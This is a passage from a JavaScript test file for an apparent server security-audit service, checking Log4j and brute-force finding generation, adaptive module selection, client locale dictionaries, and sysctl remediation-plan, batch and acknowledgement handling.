  const endpoint = byFp['web|pattern|sensitive_java_endpoint']
  const auth = byFp['web|app_auth_brute|203.0.113.20']
  assert.equal(log4j.engine, 'web')
  assert.equal(log4j.category, 'web')
  assert.equal(log4j.severity, 'high')
  assert.match(log4j.evidence, /Netherlands/)
  assert.equal(endpoint.severity, 'medium')
  assert.equal(auth.severity, 'high')
  assert.match(auth.title, /爆破后出现成功请求/)
  assert.match(auth.detail, /30 次 HTTP 401\/403/)
  assert.equal(auth.remediation.kind, 'manual')
  const belowThreshold = buildWebFindings({
    windowDays: 7, patterns: {},
    authFailures: { total: 12, byIp: [{ ip: '203.0.113.30', failCount: 12, successCount: 0, paths: ['/login'] }] },
  })
  assert.equal(belowThreshold.length, 0)
})

test('adaptive module resolution discovers capabilities and honors per-node overrides', () => {
  const facts = {
    os: { id: 'ubuntu', versionId: '24.04' },
    sysctl: { 'kernel.kptr_restrict': '1' },
    tools: { lynis: { installed: true }, yara: { installed: false } },
    components: [{ name: 'org.apache.logging.log4j:log4j-core', ecosystem: 'Maven' }],
    runtimes: [{ productId: 'apache-http-server', name: 'Apache HTTP Server', version: '2.4.58' }],
    discovery: {
      authLogs: ['auth.log'], journalctl: true,
      webLogDirs: ['apache2'], webPorts: [80],
      runtimes: ['apache-http-server'], javaRuntime: false,
      ecosystems: ['Maven'],
    },
  }
  const resolved = resolveModules(null, facts, 'standard')
  assert.ok(resolved.enabled.has('facts'))
  assert.ok(resolved.enabled.has('login'))
  assert.ok(resolved.enabled.has('web'))
  assert.ok(resolved.enabled.has('baseline'))
  assert.ok(resolved.enabled.has('vuln'))
  assert.ok(resolved.enabled.has('config'))
  assert.ok(!resolved.enabled.has('malware'), 'malware is Deep-scan only by default')
  assert.deepEqual(resolved.adaptive.ecosystems, ['Maven'])
  assert.deepEqual(resolved.adaptive.lifecycleProducts, ['apache-http-server'])
  assert.deepEqual(resolved.adaptive.signaturePacks, ['web-exploit-13-rules'])

  const forced = resolveModules({ web: 'off', malware: 'on' }, facts, 'standard')
  assert.ok(!forced.enabled.has('web'))
  assert.ok(forced.enabled.has('malware'))
  assert.equal(forced.reasons.web.mode, 'off')
  assert.match(forced.reasons.web.reason, /已关闭/)

  const bareFacts = {
    os: { id: 'debian', versionId: '12' }, sysctl: {}, tools: {}, components: [], runtimes: [],
    discovery: { authLogs: [], journalctl: false, webLogDirs: [], webPorts: [], runtimes: [], ecosystems: [] },
  }
  const bare = resolveModules(null, bareFacts, 'full')
  assert.ok(bare.enabled.has('facts'))
  assert.ok(!bare.enabled.has('login'))
  assert.ok(!bare.enabled.has('web'))
  assert.ok(!bare.enabled.has('baseline'))
  assert.ok(!bare.enabled.has('malware'))
  assert.ok(bare.enabled.has('vuln'), 'Debian OS package engine remains available')
  assert.equal(normalizeModules({ login: true, web: false, vuln: 'auto' }).login, 'on')
  assert.equal(normalizeModules({ login: true, web: false, vuln: 'auto' }).web, 'off')
})

test('client bundle registers its factory and dictionaries are aligned', async () => {
  const src = await fs.readFile(new URL('../lib/client.js', import.meta.url), 'utf8')
  const zhMatch = src.match(/const zh = (\{[\s\S]*?\n    \})\n\n    const en/)
  const enMatch = src.match(/const en = (\{[\s\S]*?\n    \})\n\n    const CSS/)
  assert.ok(zhMatch && enMatch)
  const zh = JSON.parse(zhMatch[1].replace(/,\s*\}/g, '}'))
  const en = JSON.parse(enMatch[1].replace(/,\s*\}/g, '}'))
  assert.deepEqual(Object.keys(zh).sort(), Object.keys(en).sort())
  const used = [...src.matchAll(/(?:\bt\(|tf\(t,\s*)'([a-zA-Z0-9_.]+)'/g)].map((m) => m[1])
  for (const key of new Set(used)) assert.ok(Object.hasOwn(zh, key), `missing locale key ${key}`)
  assert.ok(!/--dsw-static-/.test(src), 'must not use static colour tokens')
  assert.ok(!src.includes('@deepseek-ai/dsh-client-ui-primitives'), 'must not import Client UI packages')

  let captured = null
  globalThis.window = { __ModuleLoader__: { load(mod) { captured = mod } } }
  const React = {
    createElement() {}, useState() {}, useEffect() {}, useMemo() {}, useRef() {}, useCallback() {},
  }
  await import('../lib/client.js?test=1')
  assert.equal(captured.id, 'dsh-smart-audit')
  const plugin = captured.factory((name) => {
    if (name === 'react') return React
    throw new Error(`unexpected client require: ${name}`)
  })
  assert.equal(typeof plugin.apply, 'function')
  assert.deepEqual(plugin.inject, ['slots', 'locale'])
})

test('audit fixes: batch approval guard, acknowledged grouping and ack cleanup', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-audit-'))
  try {
    const svc = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc.init()
    svc.overview = async () => ({ nodes: [], plans: [], jobs: [], batches: [], totals: {} })
    svc.state.seeded = true
    const now = new Date().toISOString()
    const findings = [
      { id: 'f_sys1', fingerprint: 'config|sysctl|kernel.kptr_restrict', title: 'kptr', severity: 'low', category: 'configuration', engine: 'config', remediation: { kind: 'sysctl', setting: 'kernel.kptr_restrict', current: '0', desired: '1' } },
      { id: 'f_sys2', fingerprint: 'config|sysctl|net.ipv4.conf.all.send_redirects', title: 'send_redirects', severity: 'low', category: 'configuration', engine: 'config', remediation: { kind: 'sysctl', setting: 'net.ipv4.conf.all.send_redirects', current: '1', desired: '0' } },
    ]
    svc.state.nodes.node_a = {
      id: 'node_a', alias: 'node-a', hostname: 'x', user: 'root', port: 22,
      enabled: true, source: 'user', enrolledAt: now, modules: normalizeModules(null),
      schedule: { ...defaultSchedule(), enabled: false, nextRunAt: null },
      snapshot: { collectedAt: now, findings, summary: summarizeFindings(findings), engines: {} },
      lastScanAt: null, lastPrepare: null,
    }
    svc.state.plans.push({
      id: 'pl_aaaaaaaaaaaa', kind: 'sysctl', nodeId: 'node_a', nodeAlias: 'node-a',
      title: 'sysctl', status: 'planned', findingIds: ['f_sys1'], findingFingerprints: ['config|sysctl|kernel.kptr_restrict'],
      settings: [{ key: 'kernel.kptr_restrict', current: '0', desired: '1' }],
      createdAt: now, expiresAt: new Date(Date.now() + 3600_000).toISOString(),
    })
    svc.state.batches.push({
      id: 'bt_aaaaaa', status: 'planned', createdAt: now,
      items: [{ id: 'bi_aaaaaa', planId: 'pl_aaaaaaaaaaaa', nodeId: 'node_a', nodeAlias: 'node-a', title: 'sysctl', status: 'pending' }],
    })
    await svc.store.flush()

    // A plan referenced by a planned batch cannot be approved individually.
    await assert.rejects(() => svc._approvePlan('pl_aaaaaaaaaaaa'), /属于批量修复批次/)
    assert.equal(svc.state.plans[0].status, 'planned')

    // Acknowledging an item invalidates its planned batch item.
    await svc._acknowledgeFinding('f_sys1')
    assert.equal(svc.state.plans[0].status, 'stale')
    assert.equal(svc.state.batches[0].status, 'stopped')
    assert.equal(svc.state.batches[0].items[0].status, 'failed')

    // Acknowledged sysctl findings are excluded from newly generated plans.
    await svc._unacknowledgeFinding('f_sys1')
    svc.overview = async () => ({ nodes: [], plans: [], jobs: [], batches: [], totals: {} })
    // Re-mark f_sys2 acknowledged, then plan from f_sys1: only f_sys1 may be included.
    await svc._acknowledgeFinding('f_sys2')
    const planned = await svc._planRemediation('f_sys1')
    const plan = svc.state.plans.find((p) => p.id === planned.planId)
    assert.deepEqual(plan.findingIds, ['f_sys1'])
    assert.deepEqual(plan.settings.map((s) => s.key), ['kernel.kptr_restrict'])

    // Resolved acknowledgements are cleaned up so regressions are reported again.
    await svc._acknowledgeFinding('f_sys1')
    assert.equal(svc.state.acknowledgements.length, 2)
    svc._touchAcknowledgements('node_a', { findings: [findings[0]] })
    assert.equal(svc.state.acknowledgements.length, 1)
    assert.equal(svc.state.acknowledgements[0].fingerprint, 'config|sysctl|kernel.kptr_restrict')

    // Batch item converges when a plan becomes verified via recheck.
    svc.state.batches[0].status = 'partial'
    svc.state.batches[0].items[0].status = 'failed'
    svc.state.plans[0].status = 'applied'
    svc.state.plans[0].kind = 'sysctl'
    svc.state.plans[0].engine = 'config'
    svc.state.plans[0].findingIds = ['f_sys1']
    svc.state.plans[0].findingFingerprints = ['config|sysctl|kernel.kptr_restrict']
    svc.state.batches[0].items[0].planId = planned.planId
    svc._finalizePlanForJob({ verificationForPlanId: planned.planId }, { findings: [], engines: { config: 'ok' } })
    assert.equal(svc.state.plans[0].status, 'verified')
    assert.equal(svc.state.batches[0].items[0].status, 'verified')
    assert.equal(svc.state.batches[0].status, 'completed')

    svc.dispose()
    await svc.store.waitForWrites()
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('audit fixes: quick profile ignores forced modules and disabled modules mark stale', () => {
  const resolved = resolveModules({ malware: 'on', web: 'on' }, {
    os: { id: 'ubuntu' }, sysctl: {}, tools: { yara: { installed: true } },
    discovery: { webLogDirs: ['apache2'], authLogs: ['auth.log'], journalctl: true, ecosystems: [] },
  }, 'quick')
  assert.deepEqual([...resolved.enabled], ['facts'])
  assert.equal(resolved.reasons.malware.active, false)
  assert.match(resolved.reasons.malware.reason, /快速巡检/)
})

test('touching acknowledgements for one node never drops another node\'s records', () => {
  const fake = {
    state: { acknowledgements: [
      { nodeId: 'node_a', fingerprint: 'a', seenCount: 1 },
      { nodeId: 'node_b', fingerprint: 'b', seenCount: 1 },
    ] },
    _acknowledgements() { return this.state.acknowledgements },
  }
  SmartAuditService.prototype._touchAcknowledgements.call(fake, 'node_a', { findings: [{ fingerprint: 'a', title: 't' }] })
  assert.deepEqual(fake.state.acknowledgements.map((a) => a.nodeId), ['node_a', 'node_b'])
  SmartAuditService.prototype._touchAcknowledgements.call(fake, 'node_a', { findings: [] })
  assert.deepEqual(fake.state.acknowledgements.map((a) => a.nodeId), ['node_b'])
})
